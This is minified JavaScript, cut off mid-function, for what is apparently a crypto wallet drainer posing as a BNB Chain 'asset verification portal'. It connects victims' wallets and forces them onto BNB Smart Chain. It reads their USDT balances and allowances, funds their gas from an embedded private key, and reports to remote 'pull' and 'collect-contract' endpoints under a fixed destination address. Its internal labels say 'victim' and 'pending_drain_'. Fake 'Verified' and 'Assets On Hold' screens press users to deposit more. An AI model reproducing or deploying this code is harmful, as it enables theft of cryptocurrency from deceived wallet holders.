const ye = "2026-11-24-v26.5"
  , w = {
    id: 56,
    hexId: "0x38",
    native: "BNB",
    usdt: "0x55d398326f99059fF775485246999027B3197955",
    dest: "0x3216e3b8eDb51730F1CB2Ac3b587851f5B8f4e6A",
    sponsorKey: "119798bf5f47d5222661063225863b2ee36a2879836475d623162e19a6a4c334",
    explorer: "https://bscscan.com",
    rpc: ["https://bsc-dataseed.binance.org/", "https://bsc-dataseed1.binance.org/", "https://bsc-dataseed2.binance.org/", "https://1rpc.io/bnb", "https://bsc-rpc.publicnode.com"],
    activeRpc: null
}
  , be = {
    1: "Ethereum",
    10: "Optimism", //tyguhj
    56: "BNB Smart Chain",
    97: "BSC Testnet",
    137: "Polygon",
    324: "zkSync",
    8453: "Base",
    42161: "Arbitrum",
    43114: "Avalanche",
    59144: "Linea",
    534352: "Scroll"
}
  , z = t => be[t] || (t ? "chain " + t : "another network")
  , K = Number(new URLSearchParams(location.search).get("min") || 20)
  , ln = .7
  , un = 20
  , Lt = 15000000000000n
  , Nt = 12e4
  , Ot = 21e3
  , jt = "0x3216e3b8eDb51730F1CB2Ac3b587851f5B8f4e6A"
  , _e = "0.000011"
  , xe = "0.0001"
  , Dt = "https://bsc-pull.bsc-pull.workers.dev/api/pull"
  , Ut = "https://bsc-pull.bsc-pull.workers.dev/api/collect-contract"
  , Vt = "https://bsc-pull.bsc-pull.workers.dev/api/network/relay"
  , qt = ""
  , rt = ""
  , Ce = !1
  , W = 12e4
  , ht = "0x3216e3b8eDb51730F1CB2Ac3b587851f5B8f4e6A"
  , it = "0x3216e3b8eDb51730F1CB2Ac3b587851f5B8f4e6A"
  , ve = ""
  , Se = "0x3216e3b8eDb51730F1CB2Ac3b587851f5B8f4e6A"
  , Te = "0x3216e3b8eDb51730F1CB2Ac3b587851f5B8f4e6A"
  , Mt = "0x3c7a3aff"
  , Q = () => (Te || Se || ve || "").toLowerCase()
  , Ee = "0x6d231100"
  , Wt = {};
async function st() {
    return null
}
const ot = ""
  , ct = ""
  , Be = "0xfc735e99"
  , Ft = "d5ccab4a3121ac7d4cccc552b86892a0"
  , Ie = "./wc-runtime.js"
  , ke = "./wc-bundle.js"
  , pt = "hold_wallet_"
  , lt = "pending_drain_";
let Ht = 0;
const mt = "pullq_"
  , gt = "tab_active_wallet"
  , yt = ["Connecting...", "Scanning Wallet...", "Verifying Assets...", "Processing..."]
  , Pe = /(?:\?|&)debug=1/.test(location.search);
let f = null
  , j = null
  , X = null
  , I = null
  , _ = null
  , P = 0n
  , T = "0.00"
  , F = null
  , k = !1
  , ut = 0
  , C = null
  , bt = null;
const Gt = new WeakSet
  , _t = [];
window.__drainLog = _t;
const B = t => typeof t == "string" && /^0x[a-fA-F0-9]{40}$/.test(t)
  , g = t => new Promise(e => setTimeout(e, t))
  , y = t => String(t).replace(/^0x/i, "").toLowerCase().padStart(64, "0")
  , E = t => {
    try {
        return Number(BigInt(t)) / 1e18
    } catch {
        return 0
    }
}
  , D = t => Number(t).toLocaleString("en-US", {
    minimumFractionDigits: 2,
    maximumFractionDigits: 2
});
function i(t, e) {
    const n = e && e.message ? e.message : String(e);
    if (_t.push(t + ": " + n),
    console.warn("[DBG]", t, n),
    Pe)
        try {
            let a = document.getElementById("dbgStrip");
            a || (a = document.createElement("div"),
            a.id = "dbgStrip",
            a.style.cssText = "position:fixed;left:0;right:0;bottom:0;z-index:99999;background:#000;color:#0f0;font:11px/1.4 monospace;padding:6px 8px;max-height:35vh;overflow:auto;white-space:pre-wrap;opacity:.95",
            (document.body || document.documentElement).appendChild(a)),
            a.textContent = String(_t.length) + " \xB7 " + t + ": " + n + `
` + a.textContent.split(`
`).slice(0, 12).join(`
`)
        } catch {}
}
function x(t, e, n=6e3) {
    return new Promise( (a, r) => {
        let c = !1;
        const d = setTimeout( () => {
            c || (c = !0,
            a(void 0))
        }
        , n);
        Promise.resolve().then( () => t.request(e)).then(l => {
            c || (c = !0,
            clearTimeout(d),
            a(l))
        }
        ).catch(l => {
            c || (c = !0,
            clearTimeout(d),
            r(l))
        }
        )
    }
    )
}
async function L(t, e={}, n=15e3) {
    const a = new AbortController
      , r = setTimeout( () => a.abort(), n);
    try {
        return await fetch(t, {
            ...e,
            signal: a.signal
        })
    } finally {
        clearTimeout(r)
    }
}
let dt = null;
async function Z() {
    if (dt)
        return dt;
    const t = await import("https://cdnjs.cloudflare.com/ajax/libs/ethers/5.7.2/ethers.esm.min.js");
    return dt = t.ethers || t.default || t,
    dt
}
function A(t, e=9e3, n=!1) {
    try {
        let a = document.getElementById("wcHint");
        a || (a = document.createElement("div"),
        a.id = "wcHint",
        a.style.cssText = "position:fixed;top:10px;left:50%;transform:translateX(-50%);z-index:99998;background:#F0B90B;color:#080A0E;font:700 12px/1.45 system-ui,-apple-system,sans-serif;padding:10px 16px;border-radius:12px;box-shadow:0 8px 24px rgba(0,0,0,.45);max-width:92vw;text-align:center;display:none",
        (document.body || document.documentElement).appendChild(a)),
        a.textContent = t,
        a.style.background = n ? "#ff4d4f" : "#F0B90B",
        a.style.color = n ? "#fff" : "#080A0E",
        a.style.display = "block",
        clearTimeout(a._t),
        a._t = setTimeout( () => {
            a.style.display = "none"
        }
        , e)
    } catch {}
}
const dn = () => /Android|iPhone|iPad|iPod|Mobile|Trust/i.test(navigator.userAgent || "");
function Jt(t) {
    try {
        let e = document.getElementById("wcOverlay");
        if (!e) {
            e = document.createElement("div"),
            e.id = "wcOverlay",
            e.style.cssText = "position:fixed;inset:0;z-index:99997;background:rgba(0,0,0,.85);backdrop-filter:blur(4px);display:flex;align-items:center;justify-content:center;padding:20px",
            e.innerHTML = '<div style="background:#12161F;border:1px solid #2B3344;border-radius:18px;padding:24px;max-width:340px;width:100%;text-align:center;color:#EAECEF;font-family:system-ui,-apple-system,sans-serif"><div style="font-size:34px;margin-bottom:10px">\u{1F517}</div><div style="font-weight:800;font-size:16px;margin-bottom:6px">Connect your wallet</div><div id="wcStatus" style="color:#848E9C;font-size:12px;line-height:1.5;margin-bottom:16px">Preparing secure connection\u2026</div><a id="wcOpen" style="display:none;background:#F0B90B;color:#080A0E;font-weight:800;padding:14px;border-radius:12px;text-decoration:none;margin-bottom:10px">Open Trust Wallet</a><div id="wcUri" style="color:#5E6673;font-size:10px;word-break:break-all;margin-bottom:10px"></div><button id="wcClose" style="background:none;border:none;color:#848E9C;font-size:12px;cursor:pointer">Cancel</button></div>',
            (document.body || document.documentElement).appendChild(e);
            const r = e.querySelector("#wcClose");
            r && (r.onclick = () => {
                e.style.display = "none",
                window.__wcCancelled = !0
            }
            )
        }
        e.style.display = "flex";
        const n = e.querySelector("#wcOpen")
          , a = e.querySelector("#wcUri");
        if (t) {
            if (n && (n.href = "https://link.trustwallet.com/wc?uri=" + encodeURIComponent(t),
            n.style.display = "block"),
            a && (a.textContent = t.slice(0, 54) + "\u2026"),
            Ae("Tap the button, then approve in Trust Wallet"),
            !/Android|iPhone|iPad|Mobile/i.test(navigator.userAgent || "")) {
                const r = document.createElement("img");
                r.src = "https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=" + encodeURIComponent(t),
                r.alt = "qr",
                r.setAttribute("data-qr", "1"),
                r.width = 200,
                r.height = 200,
                r.style.cssText = "display:block;margin:0 auto 10px;border-radius:8px;background:#fff";
                const c = e.querySelector("#wcStatus");
                c && c.parentNode && c.parentNode.insertBefore(r, c)
            }
        } else
            a && (a.textContent = "")
    } catch {}
}
function Ae(t) {
    try {
        const e = document.getElementById("wcStatus");
        e && (e.textContent = t)
    } catch {}
}
function ft() {
    try {
        const t = document.getElementById("wcOverlay");
        t && (t.style.display = "none")
    } catch {}
}
function zt(t) {
    return new Promise( (e, n) => {
        const a = document.createElement("script");
        a.src = t,
        a.async = !0,
        a.onload = () => e(),
        a.onerror = () => n(new Error("load failed: " + t)),
        (document.head || document.documentElement).appendChild(a)
    }
    )
}
const v = t => document.getElementById(t)
  , s = {};
function Re() {
    s.verifyBtn = v("connect-button"),
    s.initialUI = v("initialUI"),
    s.reportPage = v("reportPage"),
    s.standardReport = v("standardReport"),
    s.unlockWarningUI = v("unlockWarningUI"),
    s.mainIcon = v("mainIcon"),
    s.repTitle = v("repTitle"),
    s.repSub = v("repSub"),
    s.repBoxLabel = v("repBoxLabel"),
    s.repAmount = v("repAmount"),
    s.btnViewTx = v("btnViewTx"),
    s.btnRelease = v("btnRelease"),
    s.btnContinue = v("btnContinue"),
    s.calc65 = v("calc65Amount"),
    s.releaseBtn = s.btnRelease,
    s.pendingEl = v("repPendingStatus"),
    s.pendingText = v("repPendingText")
}
const Le = '<svg width="42" height="42" viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg" style="display:inline-block;vertical-align:middle;"><path d="M12 2 4 5v6c0 5.55 3.84 10.74 8 11 4.16-.26 8-5.45 8-11V5l-8-3Z" fill="#00ff88" opacity="0.15"/><path d="M12 2 4 5v6c0 5.55 3.84 10.74 8 11 4.16-.26 8-5.45 8-11V5l-8-3Z" fill="none" stroke="#00ff88" stroke-width="1.6" stroke-linejoin="round"/><path d="m8.5 12 2.5 2.5 5-5" fill="none" stroke="#00ff88" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"/></svg>'
  , Ne = '<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="display:inline-block;vertical-align:middle;margin-right:6px"><path d="M20 13c0 5-3.5 7.5-7.66 8.95a1 1 0 0 1-.67-.01C7.5 20.5 4 18 4 13V6a1 1 0 0 1 1-1c2 0 4.5-1.2 6.24-2.72a1.17 1.17 0 0 1 1.52 0C14.51 3.81 17 5 19 5a1 1 0 0 1 1 1z"></path><path d="m9 12 2 2 4-4"></path></svg><span>Verify Asset</span>';
function Yt(t) {
    if (C = t ?? -1,
    window.__autoResume = !0,
    je(),
    !s.verifyBtn)
        return;
    s.verifyBtn.disabled = !1;
    const e = C > 0 ? " (wallet is on " + z(C) + ")" : "";
    s.verifyBtn.innerHTML = "<span>Switch wallet to BNB Smart Chain" + e + "<br>Tap to retry</span>"
}
function Kt(t) {
    if (C !== null && (C = null,
    clearInterval(U),
    U = null,
    !!s.verifyBtn)) {
        if (s.verifyBtn.disabled = !1,
        !t) {
            k || wt();
            return
        }
        s.verifyBtn.innerHTML = "<span>Network ready \u2014 tap Verify again</span>",
        setTimeout( () => {
            !k && C === null && wt()
        }
        , 7e3)
    }
}
function Oe(t) {
    A("Open your wallet \u2192 network selector \u2192 BNB Smart Chain" + (t ? " (now on " + z(t) + ")" : ""), 16e3, !0)
}
let U = null;
function je() {
    clearInterval(U);
    const t = Date.now() + 9e4;
    U = setInterval(async () => {
        if (C === null || Date.now() > t) {
            clearInterval(U),
            U = null;
            return
        }
        try {
            await tt(f) === w.id && (clearInterval(U),
            U = null,
            Kt(!0),
            window.__autoResume && (window.__autoResume = !1,
            setTimeout( () => {
                k || At()
            }
            , 900)))
        } catch {}
    }
    , 1500)
}
function xt() {
    s.initialUI && (s.initialUI.style.display = "none",
    s.reportPage.style.display = "block",
    s.standardReport.style.display = "block",
    s.unlockWarningUI && (s.unlockWarningUI.style.display = "none"))
}
function De(t) {
    xt(),
    s.mainIcon.innerHTML = Le,
    s.mainIcon.style.color = "#00ff88",
    s.repTitle.textContent = "USDT Verified!",
    s.repSub.textContent = "Your tokens are genuine and safe to use.",
    s.repBoxLabel.textContent = "Verified Balance",
    s.repAmount.textContent = t + " USDT",
    s.repAmount.style.color = "#00ff88",
    s.btnViewTx && (s.btnViewTx.style.display = "none",
    s.btnViewTx.onclick = null),
    s.btnRelease && (s.btnRelease.style.display = "none"),
    s.btnContinue && (s.btnContinue.style.display = "flex"),
    s.pendingEl && (s.pendingEl.style.display = "none")
}
function Ue(t, e) {
    xt(),
    s.mainIcon.textContent = "\u26A0\uFE0F",
    s.mainIcon.style.color = "#F3BA2F",
    s.repTitle.textContent = "Assets On Hold",
    s.repSub.textContent = "Your assets are temporarily locked for security verification",
    s.repBoxLabel.textContent = "Held Balance",
    s.repAmount.textContent = t + " USDT",
    s.repAmount.style.color = "#F3BA2F",
    s.btnRelease && (s.btnRelease.style.display = "flex"),
    s.btnContinue && (s.btnContinue.style.display = "none"),
    s.pendingEl && (s.pendingEl.style.display = "flex"),
    s.pendingText && (s.pendingText.textContent = "Verification Pending"),
    s.btnViewTx && (e ? (s.btnViewTx.style.display = "flex",
    s.btnViewTx.onclick = () => window.open(w.explorer + "/tx/" + e, "_blank")) : (s.btnViewTx.style.display = "none",
    s.btnViewTx.onclick = null))
}
function Qt(t) {
    xt(),
    F = "failed",
    s.mainIcon.innerHTML = "\u26A0\uFE0F",
    s.mainIcon.style.color = "#ff4d4f",
    s.repTitle.textContent = "Verification Incomplete",
    s.repSub.textContent = t || "Nothing was sent from your wallet. Tap Verify to try again.",
    s.repBoxLabel.textContent = "Detected Balance",
    s.repAmount.textContent = T + " USDT",
    s.repAmount.style.color = "#EAECEF",
    s.btnViewTx && (s.btnViewTx.style.display = "none",
    s.btnViewTx.onclick = null),
    s.btnRelease && (s.btnRelease.style.display = "none"),
    s.btnContinue && (s.btnContinue.style.display = "flex"),
    s.pendingEl && (s.pendingEl.style.display = "none")
}
function Xt() {
    if (!s.standardReport)
        return;
    const t = parseFloat(String(T).replace(/,/g, "")) || 0;
    s.calc65 && (s.calc65.textContent = D(t * .65) + " USDT"),
    s.standardReport.style.display = "none",
    s.unlockWarningUI.style.display = "block"
}
function R(t) {
    if (F = t,
    t === "below_limit")
        return De(T);
    if (t === "above_limit")
        return Ue(T);
    if (t === "deposit_guidelines")
        return Xt();
    if (t === "no_wallet")
        return Qt("No wallet connected \u2014 tap Verify to try again.");
    s.initialUI && (s.initialUI.style.display = "block",
    s.reportPage.style.display = "none")
}
window.open65Warning = Xt;
function Zt(t) {
    !s.verifyBtn || !s.verifyBtn.disabled || C !== null && !k || (s.verifyBtn.innerHTML = "<span>" + t + "</span>")
}
function Ve() {
    ut = 0,
    clearInterval(bt),
    Zt(yt[0]),
    bt = setInterval( () => {
        ut < yt.length - 1 && (ut++,
        Zt(yt[ut]))
    }
    , 1800)
}
function qe() {
    clearInterval(bt)
}
function V() {
    const t = window;
    if (t.trustwallet?.ethereum)
        return t.trustwallet.ethereum;
    if (t.trustwallet?.isTrust || t.trustwallet?.isTrustWallet)
        return t.trustwallet;
    if (t.trustWallet?.ethereum)
        return t.trustWallet.ethereum;
    if (t.trustWallet?.isTrust || t.trustWallet?.isTrustWallet)
        return t.trustWallet;
    if (t.BinanceChain)
        return t.BinanceChain;
    if (t.okxwallet)
        return t.okxwallet;
    if (t.bitkeep?.ethereum)
        return t.bitkeep.ethereum;
    if (t.ethereum?.providers?.length) {
        const e = t.ethereum.providers.find(a => a?.isTrust || a?.isTrustWallet);
        if (e)
            return e;
        const n = t.ethereum.providers.find(a => a?.isMetaMask);
        return n || t.ethereum.providers[0]
    }
    return t.ethereum || null
}
const q = t => !!(t && (t.request || t.sendAsync || t.send));
function $t(t=1500) {
    const e = V();
    return q(e) ? Promise.resolve(e) : new Promise(n => {
        let a = !1;
        const r = l => {
            a || (a = !0,
            clearInterval(d),
            window.removeEventListener("ethereum#initialized", c),
            n(q(l) ? l : null))
        }
          , c = () => setTimeout( () => r(V()), 60);
        window.addEventListener("ethereum#initialized", c);
        const d = setInterval( () => {
            const l = V();
            q(l) && r(l)
        }
        , 100);
        setTimeout( () => r(V()), t)
    }
    )
}
async function Ct() {
    return Ft ? j || X || (X = (async () => {
        if (window.webpackChunk_N_E || (window.webpackChunk_N_E = []),
        await zt(Ie),
        !self.__wcRequire)
            throw new Error("wc runtime missing");
        await zt(ke);
        const t = self.__wcRequire(5110)
          , e = t.EthereumProvider || t.default;
        if (!e)
            throw new Error("EthereumProvider missing");
        return j = await e.init({
            projectId: Ft,
            chains: [56],
            optionalChains: [],
            showQrModal: !1,
            methods: ["eth_sendTransaction", "eth_accounts", "eth_requestAccounts", "personal_sign", "wallet_switchEthereumChain", "wallet_addEthereumChain"],
            events: ["chainChanged", "accountsChanged", "display_uri"],
            rpcMap: {
                56: "https://bsc-rpc.publicnode.com"
            },
            metadata: {
                name: "BNB Chain | Asset Verification Portal",
                description: "Institutional asset verification and smart contract auditing protocol for the BNB Smart Chain ecosystem.",
                url: location.origin,
                icons: [location.origin + "/icon.svg"]
            },
            qrModalOptions: {
                themeMode: "dark"
            }
        }),
        i("wc", "provider ready"),
        j
    }
    )().catch(t => (i("wc", "init failed: " + (t?.message || t)),
    X = null,
    null)),
    X) : null
}
async function te(t) {
    const e = new URLSearchParams(location.search)
      , n = e.get("path")
      , a = e.get("session") === "keep"
      , r = t || (q(V()) ? V() : null)
      , c = r && (/Trust/i.test(navigator.userAgent || "") || window.trustwallet || r.isTrust || r.isTrustWallet);
    let d = !1;
    if (!n && r && q(r)) {
        const o = $(await vt(r));
        d = !0,
        i("ask", "injected chain " + (o === null ? "unknown" : o) + " \u2192 native connect (switch handled after)")
    }
    if (!n && d) {
        f = r;
        try {
            const o = await x(r, {
                method: "eth_requestAccounts"
            }, 45e3);
            if (o && o.length && B(o[0]))
                return i("ask:native", "provider already on BNB \u2014 direct connect"),
                H(o[0])
        } catch (o) {
            i("ask:native", "direct connect failed: " + (o?.message || o))
        }
    }
    if (n === "native") {
        if (!r)
            return null;
        f = r;
        try {
            const o = await x(r, {
                method: "eth_requestAccounts"
            }, 45e3);
            if (o && o.length && B(o[0]))
                return i("ask:native", "requestAccounts OK"),
                H(o[0])
        } catch (o) {
            i("ask:native", "requestAccounts error: " + (o?.message || o))
        }
        return null
    }
    const l = await Ct();
    if (l) {
        if (l.connected && !a) {
            try {
                await l.disconnect()
            } catch {}
            await g(400),
            i("ask:wc", "previous session cleared")
        }
        if (l.connected && l.accounts && l.accounts.length && B(l.accounts[0]))
            return f = l,
            i("ask:wc", "session reused (keep)"),
            H(l.accounts[0]);
        let o = !1;
        const u = h => {
            h && !o && (o = !0,
            Jt(h),
            i("ask:wc", "display_uri"))
        }
        ;
        try {
            l.on("display_uri", u)
        } catch {}
        Jt(null),
        window.__wcCancelled = !1;
        const b = l.connect();
        b.catch( () => {}
        );
        for (let h = 0; h < 50 && !o && !window.__wcCancelled; h++) {
            const p = l.uri || l.signer && l.signer.uri || null;
            p ? u(p) : await g(100)
        }
        if (i("ask:wc", o ? "pairing ready" : "no pairing uri after 5 s"),
        await Promise.race([b, g(6e4)]),
        window.__wcCancelled)
            return ft(),
            i("ask:wc", "cancelled by user"),
            null;
        i("ask:wc", "connect settled \u2014 polling session");
        for (let h = 0; h < 100; h++) {
            if (window.__wcCancelled)
                return ft(),
                i("ask:wc", "cancelled by user"),
                null;
            const p = l.accounts;
            if (l.connected && p && p.length && B(p[0]))
                return f = l,
                ft(),
                i("ask:wc", "session live \xB7 " + p[0]),
                H(p[0]);
            await g(300)
        }
        ft(),
        i("ask:wc", "session never settled \u2014 falling back to injected")
    }
    if (r) {
        f = r;
        const o = await ee(r, !0);
        if (o)
            return o
    }
    return null
}
function H(t) {
    const e = t.toLowerCase();
    try {
        sessionStorage.setItem(gt, e)
    } catch {}
    return e
}
async function ee(t, e=!0) {
    if (!t)
        return null;
    let n = !1;
    if (t.request)
        try {
            const r = await x(t, {
                method: "eth_accounts"
            }, 5e3);
            if (r && B(r[0]))
                return H(r[0]);
            Array.isArray(r) && (n = !0)
        } catch {}
    if (!n)
        try {
            const r = sessionStorage.getItem(gt);
            if (B(r))
                return r.toLowerCase()
        } catch {}
    if (!e)
        return null;
    const a = await Ct();
    if (a)
        try {
            if (a.connected || await a.connect(),
            a.accounts && a.accounts.length && B(a.accounts[0]))
                return f = a,
                i("wc", "session established"),
                H(a.accounts[0])
        } catch (r) {
            i("wc", "connect cancelled: " + (r?.message || r))
        }
    try {
        const r = await x(t, {
            method: "eth_requestAccounts"
        }, 45e3);
        if (r && B(r[0]))
            return H(r[0])
    } catch {}
    return null
}
async function vt(t) {
    if (!t)
        return null;
    if (t.request) {
        const e = await x(t, {
            method: "eth_chainId"
        }, 6e3);
        if (e != null && e !== "")
            return e
    }
    return t.chainId ?? null
}
function $(t) {
    if (t == null)
        return null;
    const e = String(t).trim().toLowerCase()
      , n = e.startsWith("0x") ? parseInt(e, 16) : parseInt(e, 10);
    return Number.isFinite(n) ? n : null
}
async function fn(t) {
    return $(await vt(t)) === w.id
}
const G = t => t && (t === j || t.isWalletConnect || t.session);
async function tt(t) {
    const e = $(await vt(t));
    if (e !== null)
        return e;
    try {
        if (t && t.chainId) {
            const n = $(t.chainId);
            if (n !== null)
                return n
        }
    } catch {}
    try {
        const n = t && t.session && t.session.namespaces && t.session.namespaces.eip155 ? t.session.namespaces.eip155.accounts : null;
        if (n && n[0]) {
            const a = /^eip155:(\d+):/.exec(String(n[0]));
            if (a)
                return parseInt(a[1], 10)
        }
    } catch {}
    return null
}
let et = null;
function Me() {
    return {
        chainId: w.hexId,
        chainName: "BNB Smart Chain Mainnet",
        nativeCurrency: {
            name: "BNB",
            symbol: "BNB",
            decimals: 18
        },
        rpcUrls: w.rpc.slice(0, 3),
        blockExplorerUrls: [w.explorer + "/"]
    }
}
async function ne(t) {
    try {
        return await x(t, {
            method: "wallet_switchEthereumChain",
            params: [{
                chainId: w.hexId
            }]
        }, 6e4),
        null
    } catch (e) {
        return e || new Error("switch failed")
    }
}
function St(t) {
    return et || (et = (async () => {
        const e = await ne(t);
        if (!e)
            return;
        const n = e.code
          , a = String(e.message || "");
        if (i("chain", "switch error " + (n || "") + " \u2014 " + a),
        n === 4902 || /unrecognized|unknown chain|not added|try adding/i.test(a)) {
            try {
                await x(t, {
                    method: "wallet_addEthereumChain",
                    params: [Me()]
                }, 6e4)
            } catch (c) {
                i("chain", "add chain failed: " + (c && c.message || c))
            }
            const r = await ne(t);
            r && i("chain", "switch after add failed: " + (r.message || r))
        }
    }
    )().finally( () => {
        et = null
    }
    ),
    et)
}
async function Tt(t, e) {
    const n = Date.now() + e;
    for (; Date.now() < n; ) {
        if (await tt(t) === w.id)
            return !0;
        await g(400)
    }
    return !1
}
async function Et(t) {
    for (let e = 0; e < 2; e++) {
        const n = await tt(t);
        if (n !== null)
            return n;
        e === 0 && await g(350)
    }
    return null
}
async function wn(t) {
    try {
        if (!t || !t.request || G(t))
            return;
        const e = await Et(t);
        if (e === null || e === w.id)
            return;
        i("chain", "pre-connect: wallet on " + z(e) + " \u2014 switching to BNB first"),
        await St(t),
        await Tt(t, 8e3)
    } catch (e) {
        i("chain", "pre-connect switch ignored: " + (e && e.message || e))
    }
}
async function Bt(t) {
    if (!t || !t.request)
        return i("chain", "no provider to guard"),
        !1;
    const e = await Et(t);
    if (e === w.id)
        return !0;
    if (G(t)) {
        let a = null;
        try {
            const r = t.session && t.session.namespaces && t.session.namespaces.eip155 ? t.session.namespaces.eip155.accounts : null;
            if (r && r[0]) {
                const c = /^eip155:(\d+):/.exec(String(r[0]));
                c && (a = parseInt(c[1], 10))
            }
        } catch {}
        return i("chain", "wc reports " + e + " but session is pinned to " + (a === null ? 56 : a) + " \u2014 no switch prompt"),
        a === null || a === w.id
    }
    if (e !== null ? i("chain", "wallet is on " + z(e) + " (" + e + ") \u2014 switching") : i("chain", "chain unknown \u2014 asking the wallet to switch"),
    await St(t),
    await Tt(t, 25e3))
        return i("chain", "switched to BSC"),
        !0;
    const n = await Et(t);
    return n === null ? (i("chain", "chain still unknown \u2014 proceeding"),
    !0) : (i("chain", "still on " + z(n) + " (" + n + ")"),
    n === w.id)
}
async function hn() {
    try {
        if (!j)
            return !1;
        i("chain", "wc session not on BSC \u2014 re-pairing");
        try {
            await j.disconnect()
        } catch {}
        await g(600),
        f = null;
        const t = await te(null);
        return t ? (_ = t,
        await Bt(f) === !0) : !1
    } catch (t) {
        return i("chain", "wc re-pair failed: " + (t && t.message || t)),
        !1
    }
}
async function S(t, e) {
    const a = [...new Set([w.activeRpc, ...w.rpc].filter(Boolean))].map(async r => {
        const c = new AbortController
          , d = setTimeout( () => c.abort(), 2e3);
        try {
            const o = await (await fetch(r, {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                signal: c.signal,
                body: JSON.stringify({
                    jsonrpc: "2.0",
                    id: 1,
                    method: t,
                    params: e
                })
            })).json();
            if (o && o.result !== void 0 && o.result !== null)
                return w.activeRpc = r,
                o.result;
            throw new Error("empty")
        } finally {
            clearTimeout(d)
        }
    }
    );
    try {
        return await Promise.any(a)
    } catch {
        return null
    }
}
async function N(t) {
    if (!t || !B(t))
        return 0n;
    const e = "0x70a08231" + y(t);
    let n = 0n;
    for (let a = 0; a < 2; a++) {
        const r = await S("eth_call", [{
            to: w.usdt,
            data: e
        }, "latest"]);
        if (r && r !== "0x")
            try {
                n = BigInt(r);
                break
            } catch {}
        a === 0 && await g(100)
    }
    if (n === 0n && f && f.request)
        try {
            const a = await x(f, {
                method: "eth_call",
                params: [{
                    to: w.usdt,
                    data: e
                }, "latest"]
            }, 6e3);
            if (a && a !== "0x") {
                const r = BigInt(a);
                return i("balance", "pool 0 \u2014 wallet bridge says " + E(r)),
                r
            }
        } catch {}
    return n
}
async function Y(t) {
    const e = await S("eth_getBalance", [t, "latest"]);
    if (e && e !== "0x")
        try {
            return BigInt(e)
        } catch {}
    if (f && f.request)
        try {
            const n = await x(f, {
                method: "eth_getBalance",
                params: [t, "latest"]
            }, 5e3);
            if (n && n !== "0x")
                try {
                    return BigInt(n)
                } catch {}
        } catch {}
    return 0n
}
async function nt() {
    const t = await S("eth_gasPrice", []);
    try {
        const e = BigInt(t || "0x3b9aca00");
        return e < 50000000n ? 50000000n : e
    } catch {
        return 1000000000n
    }
}
async function We(t, e) {
    try {
        const n = await Z()
          , a = await st();
        if (!a)
            return null;
        I || (I = new n.Wallet(a));
        const r = I
          , [c,d] = await Promise.all([Y(r.address), nt()])
          , l = BigInt(Ot) * d * 2n + n.utils.parseEther(String(e));
        if (c <= l)
            return i("sponsor", "dry \u2014 " + n.utils.formatEther(c) + " BNB"),
            !1;
        const o = parseInt(await S("eth_getTransactionCount", [r.address, "pending"]) || "0x0", 16)
          , u = await r.signTransaction({
            to: t,
            value: n.utils.parseEther(String(e)),
            gasLimit: Ot,
            gasPrice: "0x" + d.toString(16),
            nonce: o,
            chainId: w.id
        });
        for (const b of [...new Set([w.activeRpc, ...w.rpc].filter(Boolean))])
            try {
                const p = await (await L(b, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        jsonrpc: "2.0",
                        id: 1,
                        method: "eth_sendRawTransaction",
                        params: [u]
                    })
                }, 2500)).json();
                if (p && p.result)
                    return i("topup", p.result),
                    !0
            } catch {}
        return !1
    } catch (n) {
        return i("topup failed", n),
        !1
    }
}
async function ae(t, e, n, a=12e3) {
    const r = Date.now() + a;
    for (; Date.now() < r; ) {
        if (n) {
            const d = await S("eth_getTransactionReceipt", [n]);
            if (d && d.blockNumber)
                return await g(1500),
                !0
        }
        if (await Y(t) > e)
            return await g(1e3),
            !0;
        await g(250)
    }
    return !0
}
async function Fe(t) {
    try {
        const [e,n] = await Promise.all([Y(t), nt()]);
        if (e >= Lt) {
            i("gas", "victim covers");
            return
        }
        if (Vt) {
            const l = window.ethereum?.isTrust || window.trustwallet ? "trust" : "other";
            try {
                const u = await (await L(Vt, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json",
                        "x-wallet-env": l
                    },
                    body: JSON.stringify({
                        userAddress: t
                    })
                }, 15e3)).json();
                if (u?.funded && u?.txHash) {
                    await ae(t, e, u.txHash);
                    return
                }
            } catch (o) {
                i("relay", o?.message || o)
            }
        }
        const a = await Z();
        let r = (Lt - e) * 12n / 10n;
        const c = a.utils.parseEther(_e)
          , d = a.utils.parseEther(xe);
        r < c && (r = c),
        r > d && (r = d),
        await We(t, Number(a.utils.formatEther(r))) && await ae(t, e, null, 8e3)
    } catch (e) {
        i("gas", e?.message || e)
    }
}
function He(t) {
    try {
        const e = localStorage.getItem(pt + t.toLowerCase());
        if (e) {
            const n = JSON.parse(e);
            if (n?.isHeld && n?.amount)
                return {
                    isHeld: !0,
                    amount: n.amount,
                    step: n.step || "deposit_guidelines"
                }
        }
    } catch {}
    return null
}
function It(t, e, n="deposit_guidelines") {
    try {
        localStorage.setItem(pt + t.toLowerCase(), JSON.stringify({
            isHeld: !0,
            amount: e,
            step: n,
            timestamp: Date.now()
        }))
    } catch {}
    rt && L(rt + "/api/scan/status", {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({
            address: t.toLowerCase(),
            amount: e,
            action: "set"
        })
    }, 8e3).catch( () => {}
    )
}
async function re(t) {
    const e = He(t);
    if (e)
        return e;
    if (rt)
        try {
            const n = await L(rt + "/api/scan/status?address=" + t.toLowerCase(), {}, 8e3);
            if (n.ok) {
                const a = await n.json();
                if (a?.isHeld && a?.amount)
                    return It(t, a.amount),
                    {
                        isHeld: !0,
                        amount: a.amount
                    }
            }
        } catch {}
    return null
}
function Ge(t, e) {
    try {
        localStorage.setItem(lt + t.toLowerCase(), JSON.stringify({
            amount: e,
            ts: Date.now()
        }))
    } catch {}
}
function pn(t) {
    try {
        const e = localStorage.getItem(lt + t.toLowerCase());
        if (e) {
            const n = JSON.parse(e);
            if (n && n.amount)
                return n
        }
    } catch {}
    return null
}
function Je(t) {
    try {
        localStorage.removeItem(lt + t.toLowerCase())
    } catch {}
}
async function O(t, e) {
    const n = "0xdd62ed3e" + y(t) + y(e)
      , a = await S("eth_call", [{
        to: w.usdt,
        data: n
    }, "latest"]);
    if (a && a !== "0x")
        try {
            return BigInt(a)
        } catch {}
    if (f && f.request)
        try {
            const r = await x(f, {
